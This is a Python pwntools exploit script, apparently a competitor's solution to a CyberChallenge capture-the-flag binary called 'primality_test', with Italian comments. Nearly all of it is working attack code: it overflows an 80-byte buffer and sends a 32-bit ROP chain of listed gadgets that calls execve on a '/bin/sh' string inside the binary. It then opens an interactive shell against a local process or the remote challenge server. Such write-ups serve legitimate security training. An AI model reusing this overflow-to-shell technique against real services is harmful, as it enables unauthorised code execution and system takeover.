#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template primality_test
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'primality_test')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("rop.challs.cyberchallenge.it", 9130)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)

'''
0x08048606 : pop eax ; int 0x80
0x08048873 : pop ebp ; cld ; leave ; ret
0x08048603 : pop ebp ; jmp 0x8048590
0x080488f7 : pop ebp ; lea esp, [ecx - 4] ; ret
0x0804872b : pop ebp ; ret
0x080488f6 : pop ebx ; pop ebp ; lea esp, [ecx - 4] ; ret
0x08048609 : pop ebx ; pop ecx ; ret
0x08048958 : pop ebx ; pop esi ; pop edi ; pop ebp ; ret
0x08048435 : pop ebx ; ret
0x0804860c : pop edx ; ret
0x0804860a : pop ecx ; ret
0x08048609 : pop ebx ; pop ecx ; ret
'''


offset = 80



pop_eax_int80 = 0x08048606
pop_ebx = 0x08048435
pop_ebx_ecx = 0x08048609
pop_ebx_esi_edi_ebp = 0x08048958
pop_edx = 0x0804860c
# pop_ecx = 0x0804860a      # Finisce per 0x0a --> '\n' quindi quando leggo quello dice "ah ok hai premuto invio mi fermo" DA NON USARE

# binshLibc = 0xf7f30140

binsh_insideBinary = 0x8049991


payload = flat(
    b"A"*offset,
    pop_ebx_ecx, binsh_insideBinary, 0,
    pop_edx, 0,
    # pop_ecx, 0,
    pop_eax_int80, 0x0b
)

# Provo a vedere se riesco a tornare al main

# main = 0x8048877

# Funziona
# payload = flat(
#     b'A'*64,
#     b'A'*16,
#     main
# )

# Funziona
# payload = flat(
#     b'A'*offset,
#     main
# )

io = start()


print(io.recvuntil(b"Enter a number: "))

io.sendline(payload)

io.interactive()

